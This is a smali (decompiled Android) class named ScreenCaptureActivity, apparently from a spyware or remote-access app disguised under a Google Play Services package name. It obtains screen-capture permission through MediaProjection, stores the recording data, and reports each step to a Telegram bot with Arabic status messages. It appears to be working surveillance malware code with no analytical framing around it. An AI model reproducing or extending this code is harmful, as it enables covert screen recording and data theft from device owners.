.class public Lcom/google/android/gms/services/ScreenCaptureActivity;
.super Landroid/app/Activity;
.source "ScreenCaptureActivity.java"


# static fields
.field private static final REQUEST_SCREEN_CAPTURE:I = 0x3e9


# direct methods
.method public constructor <init>()V
    .locals 0

    .prologue
    .line 9
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    return-void
.end method


# virtual methods
.method protected onActivityResult(IILandroid/content/Intent;)V
    .locals 1

    .prologue
    .line 35
    invoke-super {p0, p1, p2, p3}, Landroid/app/Activity;->onActivityResult(IILandroid/content/Intent;)V

    .line 37
    const/16 v0, 0x3e9

    if-ne p1, v0, :cond_0

    .line 38
    const/4 v0, -0x1

    if-ne p2, v0, :cond_1

    if-eqz p3, :cond_1

    .line 39
    const-string v0, "\u2705 [ScreenCapture] \u062a\u0645 \u0645\u0646\u062d \u0627\u0644\u0625\u0630\u0646 - \u062d\u0641\u0638 \u0627\u0644\u0628\u064a\u0627\u0646\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 40
    invoke-static {p2, p3}, Lcom/google/android/gms/services/Features;->saveScreenRecordData(ILandroid/content/Intent;)V

    .line 44
    :goto_0
    invoke-virtual {p0}, Lcom/google/android/gms/services/ScreenCaptureActivity;->finish()V

    .line 46
    :cond_0
    return-void

    .line 42
    :cond_1
    const-string v0, "\u274c [ScreenCapture] \u062a\u0645 \u0631\u0641\u0636 \u0627\u0644\u0625\u0630\u0646"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method protected onCreate(Landroid/os/Bundle;)V
    .locals 3

    .prologue
    .line 14
    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    .line 17
    const-string v0, "\ud83d\udd0d [ScreenCapture] \u062a\u0645 \u0641\u062a\u062d \u0627\u0644\u0646\u0634\u0627\u0637"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 20
    :try_start_0
    const-string v0, "media_projection"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/ScreenCaptureActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/media/projection/MediaProjectionManager;

    .line 21
    if-eqz v0, :cond_0

    .line 22
    invoke-virtual {v0}, Landroid/media/projection/MediaProjectionManager;->createScreenCaptureIntent()Landroid/content/Intent;

    move-result-object v0

    const/16 v1, 0x3e9

    invoke-virtual {p0, v0, v1}, Lcom/google/android/gms/services/ScreenCaptureActivity;->startActivityForResult(Landroid/content/Intent;I)V

    .line 31
    :goto_0
    return-void

    .line 24
    :cond_0
    const-string v0, "\u274c [ScreenCapture] MediaProjectionManager \u063a\u064a\u0631 \u0645\u062a\u0627\u062d"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 25
    invoke-virtual {p0}, Lcom/google/android/gms/services/ScreenCaptureActivity;->finish()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 27
    :catch_0
    move-exception v0

    .line 28
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c [ScreenCapture] \u062e\u0637\u0623: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 29
    invoke-virtual {p0}, Lcom/google/android/gms/services/ScreenCaptureActivity;->finish()V

    goto :goto_0
.end method
